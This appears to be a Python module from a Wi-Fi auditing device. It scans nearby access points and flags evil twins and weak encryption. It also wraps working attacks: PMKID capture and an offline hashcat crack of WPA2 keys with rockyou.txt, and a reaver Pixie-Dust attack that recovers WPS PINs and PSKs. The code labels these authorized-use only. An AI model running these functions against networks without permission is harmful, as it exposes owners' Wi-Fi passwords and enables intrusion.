"""Live Wi-Fi scan of nearby access points, for the PC and Pi builds.

Uses the device's own Wi-Fi: NetworkManager (``nmcli``) when present, otherwise
``iw``. A plain scan of nearby APs needs no extra hardware. PMKID capture and the
offline crack (``capture_pmkid`` / ``crack``) need a monitor-capable adapter and
the hcxtools; they are clientless (no deauth), for authorized targets only.

Phones cannot use this through Termux: Android keeps Wi-Fi scan results behind
its own framework, out of reach of the Linux user space FLIPFLOP runs in.
"""
from __future__ import annotations

import shutil
import subprocess
from dataclasses import dataclass
from typing import Callable


class WifiError(Exception):
    """Cannot scan: no tool, no Wi-Fi device, or the scan itself failed."""


@dataclass
class AP:
    ssid: str
    bssid: str
    channel: str
    signal: str
    security: str


def _run(cmd: list[str], timeout: int = 30) -> subprocess.CompletedProcess:
    return subprocess.run(cmd, capture_output=True, text=True, errors="replace", timeout=timeout)


def scan(progress: Callable[[int], None] = lambda n: None) -> list[AP]:
    """Return nearby access points, strongest signal first."""
    if shutil.which("nmcli"):
        return _scan_nmcli(progress)
    if shutil.which("iw"):
        return _scan_iw(progress)
    raise WifiError("nmcli·iw가 없습니다. 네트워크 도구를 설치하세요(PC·파이).")


def _pct(signal: str) -> int:
    try:
        return int(signal.rstrip("%"))
    except ValueError:
        return -1


def _split_terse(line: str) -> list[str]:
    """Split one nmcli --terse line on unescaped ':' (BSSID octets are '\\:')."""
    parts: list[str] = []
    cur: list[str] = []
    i = 0
    while i < len(line):
        c = line[i]
        if c == "\\" and i + 1 < len(line):
            cur.append(line[i + 1])
            i += 2
            continue
        if c == ":":
            parts.append("".join(cur))
            cur = []
            i += 1
            continue
        cur.append(c)
        i += 1
    parts.append("".join(cur))
    return parts


def _scan_nmcli(progress: Callable[[int], None]) -> list[AP]:
    try:
        done = _run(["nmcli", "-t", "-f", "SSID,BSSID,CHAN,SIGNAL,SECURITY",
                     "dev", "wifi", "list", "--rescan", "yes"])
    except subprocess.TimeoutExpired:
        raise WifiError("스캔이 시간 초과됐습니다") from None
    except OSError as exc:
        raise WifiError(str(exc)) from None
    if done.returncode != 0:
        raise WifiError(done.stderr.strip() or "nmcli 스캔 실패")
    aps: dict[str, AP] = {}
    for line in done.stdout.splitlines():
        parts = _split_terse(line)
        if len(parts) < 5:
            continue
        ssid, bssid, chan, signal, sec = parts[0], parts[1], parts[2], parts[3], parts[4]
        aps[bssid or ssid] = AP(ssid, bssid, chan or "?",
                                f"{signal}%" if signal else "?", sec or "열림")
    out = sorted(aps.values(), key=lambda a: _pct(a.signal), reverse=True)
    progress(len(out))
    return out


def _iw_iface() -> str | None:
    try:
        done = _run(["iw", "dev"])
    except OSError:
        return None
    for line in done.stdout.splitlines():
        line = line.strip()
        if line.startswith("Interface "):
            return line.split()[1]
    return None


def _scan_iw(progress: Callable[[int], None]) -> list[AP]:
    iface = _iw_iface()
    if not iface:
        raise WifiError("와이파이 인터페이스를 찾지 못했습니다")
    try:
        done = _run(["iw", "dev", iface, "scan"])
    except subprocess.TimeoutExpired:
        raise WifiError("스캔이 시간 초과됐습니다") from None
    except OSError as exc:
        raise WifiError(str(exc)) from None
    if done.returncode != 0:
        raise WifiError((done.stderr.strip() or "iw 스캔 실패") + " (루트 권한이 필요할 수 있습니다)")
    aps: list[AP] = []
    cur: AP | None = None
    for raw in done.stdout.splitlines():
        line = raw.strip()
        if line.startswith("BSS "):
            if cur:
                aps.append(cur)
            cur = AP("", line[4:].split("(")[0].strip(), "?", "?", "열림")
        elif cur is None:
            continue
        elif line.startswith("SSID:"):
            cur.ssid = line[5:].strip()
        elif line.startswith("signal:"):
            cur.signal = line.split(":", 1)[1].strip()
        elif line.startswith("DS Parameter set: channel"):
            cur.channel = line.rsplit("channel", 1)[1].strip()
        elif "RSN:" in line:
            cur.security = "WPA2/3"
        elif "WPA:" in line and cur.security == "열림":
            cur.security = "WPA"
    if cur:
        aps.append(cur)
    progress(len(aps))
    return aps


_OPEN = {"", "--", "none", "open", "열림", "열린"}


def _is_open(ap: "AP") -> bool:
    sec = (ap.security or "").strip().lower()
    return sec in _OPEN or "오픈" in sec


def audit_aps(aps: list["AP"]) -> list[tuple[str, str, str]]:
    """Inspect scanned access points for signs worth a defensive look — the
    "check this place" idea: rogue open hotspots, weak crypto, evil-twin clones,
    hidden SSIDs. Returns (severity, title, detail), most serious first.

    This reads only what a normal scan already reveals; it neither connects nor
    attacks. Findings are prompts to look closer, not proof of an attack.
    """
    findings: list[tuple[str, str, str]] = []
    by_ssid: dict[str, list[AP]] = {}
    for ap in aps:
        if ap.ssid:
            by_ssid.setdefault(ap.ssid, []).append(ap)

    for ssid, group in by_ssid.items():
        opens = [a for a in group if _is_open(a)]
        secured = [a for a in group if not _is_open(a)]
        if opens and secured:
            findings.append(("high", f"이블 트윈 의심: {ssid}",
                             "같은 이름의 AP가 하나는 암호 없이 열려 있습니다. "
                             "정상 AP를 흉내 낸 가짜(피싱)일 수 있으니 연결하지 마세요."))

    for ap in aps:
        name = ap.ssid or "(숨김 SSID)"
        sec = (ap.security or "").upper()
        if not ap.ssid:
            findings.append(("info", f"숨김 SSID · ch{ap.channel}",
                             f"이름을 숨긴 AP (BSSID {ap.bssid or '불명'}). 그 자체로 위협은 아닙니다."))
        elif _is_open(ap):
            findings.append(("low", f"암호 없는 AP: {name}",
                             "열린 네트워크 — 붙으면 트래픽이 평문으로 노출됩니다. "
                             "공용 핫스팟을 가장한 함정일 수 있습니다."))
        elif "WEP" in sec:
            findings.append(("medium", f"취약한 WEP: {name}",
                             "WEP 암호는 수 분 내 깨집니다. 안전하지 않습니다."))
        elif "WPA" in sec and "WPA2" not in sec and "WPA3" not in sec:
            findings.append(("low", f"구형 WPA: {name}", f"보안 {ap.security}. 최신 기기는 WPA2/3을 쓰세요."))

    order = {"high": 0, "medium": 1, "low": 2, "info": 3}
    findings.sort(key=lambda f: order.get(f[0], 9))
    return findings


# --------------------------------------------------------------------------
# PMKID capture + offline crack (authorized targets only).
#
# PMKID is clientless: the AP hands it over on the first association attempt, so
# there is NO deauthentication and no client is knocked off — which is why we use
# it instead of the classic 4-way-handshake-via-deauth. Capture needs a monitor-
# capable adapter + hcxdumptool; the crack is an offline dictionary run (hashcat).
# Both act on WPA2-PSK you are authorized to test, and the device logs them.
# --------------------------------------------------------------------------
_WORDLISTS = ("/usr/share/wordlists/rockyou.txt",
              "/usr/share/wordlists/rockyou.txt.gz",
              "/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt")


def _tool(*names: str) -> str | None:
    for n in names:
        found = shutil.which(n)
        if found:
            return found
    return None


def default_wordlist() -> str | None:
    """A common system wordlist, if one is installed."""
    import os
    for w in _WORDLISTS:
        if os.path.exists(w):
            return w
    return None


def _mac(hexstr: str) -> str:
    h = hexstr.strip().lower()
    if len(h) == 12 and all(c in "0123456789abcdef" for c in h):
        return ":".join(h[i:i + 2] for i in range(0, 12, 2)).upper()
    return hexstr


def _essid(hexstr: str) -> str:
    try:
        return bytes.fromhex(hexstr).decode("utf-8", "replace") or "(숨김)"
    except ValueError:
        return hexstr


def _parse_22000(path: str) -> list[tuple[str, str]]:
    """Distinct (BSSID, ESSID) captured, from a hashcat 22000 hash file.
    Line: WPA*01*PMKID*MAC_AP*MAC_STA*ESSID_hex*... (PMKID) or WPA*02*... (EAPOL)."""
    import os
    targets: list[tuple[str, str]] = []
    if not os.path.exists(path):
        return targets
    try:
        with open(path, encoding="utf-8", errors="replace") as fh:
            for line in fh:
                p = line.strip().split("*")
                if len(p) >= 6 and p[0].upper().startswith("WPA"):
                    t = (_mac(p[3]), _essid(p[5]))
                    if t not in targets:
                        targets.append(t)
    except OSError:
        pass
    return targets


def capture_pmkid(iface: str | None = None, seconds: int = 25) -> tuple[str, list[tuple[str, str]]]:
    """Capture PMKIDs for `seconds` (clientless, no deauth) and convert to a
    hashcat 22000 file. Returns (hashfile, [(bssid, essid), …]). Needs root +
    a monitor-capable adapter. Authorized targets only; the caller logs it."""
    import os
    import tempfile
    dump = _tool("hcxdumptool")
    if not dump:
        raise WifiError("hcxdumptool이 없습니다 (apt install hcxdumptool) — 모니터 가능한 어댑터 필요.")
    iface = iface or _iw_iface()
    if not iface:
        raise WifiError("와이파이 인터페이스를 찾지 못했습니다.")
    work = tempfile.mkdtemp(prefix="ff-wifi-")
    pcap = os.path.join(work, "cap.pcapng")
    hashf = os.path.join(work, "cap.22000")
    # --disable_deauthentication keeps it clientless (PMKID only, no client kicked off)
    cmd = ["timeout", str(seconds), dump, "-i", iface, "-w", pcap,
           "--disable_deauthentication"]
    try:
        _run(cmd, timeout=seconds + 15)
    except subprocess.TimeoutExpired:
        pass                                      # the timeout wrapper is the normal stop
    except OSError as exc:
        raise WifiError(str(exc)) from None
    if not os.path.exists(pcap) or os.path.getsize(pcap) == 0:
        raise WifiError("캡처 실패 — 모니터 가능한 어댑터와 루트 권한을 확인하세요.")
    conv = _tool("hcxpcapngtool")
    if not conv:
        raise WifiError("hcxpcapngtool이 없습니다 (apt install hcxtools).")
    try:
        _run([conv, "-o", hashf, pcap], timeout=60)
    except OSError as exc:
        raise WifiError(str(exc)) from None
    return hashf, _parse_22000(hashf)


def _parse_cracked(text: str) -> list[tuple[str, str]]:
    out: list[tuple[str, str]] = []
    for line in text.splitlines():
        line = line.strip()
        if not line or ":" not in line:
            continue
        hashline, pw = line.rsplit(":", 1)
        p = hashline.split("*")
        essid = _essid(p[5]) if len(p) >= 6 else "?"
        out.append((essid, pw))
    return out


def crack(hashfile: str, wordlist: str | None = None, timeout: int = 1800) -> list[tuple[str, str]]:
    """Offline dictionary crack of a 22000 hash file with hashcat (mode 22000).
    Returns [(essid, password), …] for what cracked. Authorized use only."""
    import os
    if not os.path.exists(hashfile) or os.path.getsize(hashfile) == 0:
        raise WifiError("해시가 없습니다 — 먼저 PMKID를 캡처하세요.")
    wordlist = wordlist or default_wordlist()
    if not wordlist or not os.path.exists(wordlist):
        raise WifiError("워드리스트가 없습니다 (예: rockyou.txt)를 준비하세요.")
    hc = _tool("hashcat")
    if not hc:
        raise WifiError("hashcat이 없습니다 (apt install hashcat).")
    try:
        _run([hc, "-m", "22000", "-a", "0", "--potfile-disable", "--quiet",
              hashfile, wordlist], timeout=timeout)
        show = _run([hc, "-m", "22000", "--show", "--quiet", hashfile], timeout=60)
    except subprocess.TimeoutExpired:
        raise WifiError("크랙 시간 초과 — 더 작은 워드리스트로 시도하세요.") from None
    except OSError as exc:
        raise WifiError(str(exc)) from None
    return _parse_cracked(show.stdout)


# --------------------------------------------------------------------------
# WPS Pixie-Dust (authorized targets only).
#
# Many routers leak enough WPS registrar entropy that the PIN — and thus the WPA
# PSK — can be recovered offline in seconds (the "pixie dust" weakness). `wash`
# lists WPS-enabled APs; `reaver -K` runs the pixie-dust attack on one. Needs a
# monitor-capable adapter. Authorized use only; the device logs it.
# --------------------------------------------------------------------------
def _is_mac(s: str) -> bool:
    return len(s) == 17 and s.count(":") == 5


def _parse_wash(text: str) -> list[tuple[str, str, str]]:
    """Parse wash rows → (bssid, channel, essid). Columns: BSSID Ch dBm WPS Lck ESSID."""
    aps: list[tuple[str, str, str]] = []
    for line in text.splitlines():
        p = line.split()
        if len(p) >= 6 and _is_mac(p[0]):
            aps.append((p[0], p[1], " ".join(p[5:])))
    return aps


def wps_scan(iface: str | None = None, seconds: int = 15) -> list[tuple[str, str, str]]:
    """List WPS-enabled APs with wash → (bssid, channel, essid). Needs root +
    a monitor-capable adapter. Read-only discovery."""
    wash = _tool("wash")
    if not wash:
        raise WifiError("wash가 없습니다 (apt install reaver) — 모니터 가능한 어댑터 필요.")
    iface = iface or _iw_iface()
    if not iface:
        raise WifiError("와이파이 인터페이스를 찾지 못했습니다.")
    try:
        done = _run(["timeout", str(seconds), wash, "-i", iface], timeout=seconds + 12)
    except subprocess.TimeoutExpired:
        raise WifiError("WPS 스캔 시간 초과") from None
    except OSError as exc:
        raise WifiError(str(exc)) from None
    low = (done.stderr or "").lower()
    if "monitor" in low or "operation not permitted" in low:
        raise WifiError("모니터 모드가 필요합니다 (루트 + 모니터 가능 어댑터).")
    return _parse_wash(done.stdout or "")


def _parse_reaver(text: str) -> dict[str, str]:
    res: dict[str, str] = {}
    keys = {"WPS PIN:": "pin", "WPA PSK:": "psk", "AP SSID:": "ssid"}
    for line in text.splitlines():
        line = line.strip()
        for marker, key in keys.items():
            if marker in line:
                res[key] = line.split(marker, 1)[1].strip().strip("'\"")
    return res


def wps_pixie(iface: str, bssid: str, channel: str, timeout: int = 180) -> dict[str, str]:
    """Run reaver's pixie-dust attack on one AP. Returns {pin, psk, ssid} on
    success. Authorized targets only; the caller logs it."""
    reaver = _tool("reaver")
    if not reaver:
        raise WifiError("reaver가 없습니다 (apt install reaver).")
    try:
        done = _run(["timeout", str(timeout), reaver, "-i", iface, "-b", bssid,
                     "-c", str(channel), "-K", "1", "-N", "-vv"], timeout=timeout + 15)
    except subprocess.TimeoutExpired:
        raise WifiError("WPS 시도 시간 초과.") from None
    except OSError as exc:
        raise WifiError(str(exc)) from None
    text = f"{done.stdout}\n{done.stderr}"
    res = _parse_reaver(text)
    if not res.get("psk") and not res.get("pin"):
        if "not vulnerable" in text.lower() or "pixiewps" in text.lower():
            raise WifiError("이 AP는 Pixie-Dust에 취약하지 않은 것 같습니다.")
        raise WifiError("WPS PIN/PSK를 얻지 못했습니다 (신호·WPS 락 상태 확인).")
    return res
